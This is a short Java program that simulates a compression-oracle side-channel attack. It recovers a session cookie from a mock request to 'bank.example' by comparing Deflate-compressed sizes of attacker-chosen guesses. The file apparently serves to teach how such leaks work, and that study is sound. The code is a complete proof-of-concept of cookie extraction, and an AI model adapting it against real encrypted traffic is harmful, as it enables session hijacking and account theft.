import java.util.LinkedHashMap;
import java.util.Map;
import java.util.zip.Deflater;

public class Oracle {
    // The sizes an eavesdropper sees: encryption hides the bytes, not how many there are.
    static int compressedSize(byte[] data) {
        Deflater d = new Deflater(Deflater.BEST_COMPRESSION, true);
        d.setInput(data);
        d.finish();
        byte[] buf = new byte[1024];
        int n = 0;
        while (!d.finished()) n += d.deflate(buf);
        d.end();
        return n;
    }

    // The victim's request: attacker-chosen text, then a secret cookie, compressed together.
    static byte[] request(String attackerText) {
        return ("GET /search?q=" + attackerText
            + " HTTP/1.1\r\nHost: bank.example\r\nCookie: session=7f3e9a\r\n\r\n").getBytes();
    }

    public static void main(String[] args) {
        String known = "session=";
        for (int round = 0; round < 6; round++) {
            Map<Character, Integer> sizes = new LinkedHashMap<>();
            for (char c : "0123456789abcdef".toCharArray()) sizes.put(c, compressedSize(request(known + c)));
            int best = sizes.values().stream().min(Integer::compare).get();
            StringBuilder winners = new StringBuilder();
            int others = Integer.MAX_VALUE;
            for (var e : sizes.entrySet()) {
                if (e.getValue() == best) winners.append(e.getKey());
                else others = Math.min(others, e.getValue());
            }
            System.out.println("guess " + known + "? -> " + best + " bytes for '" + winners + "', others >= " + others);
            known += winners.charAt(0);
        }
        System.out.println("recovered: " + known);
    }
}
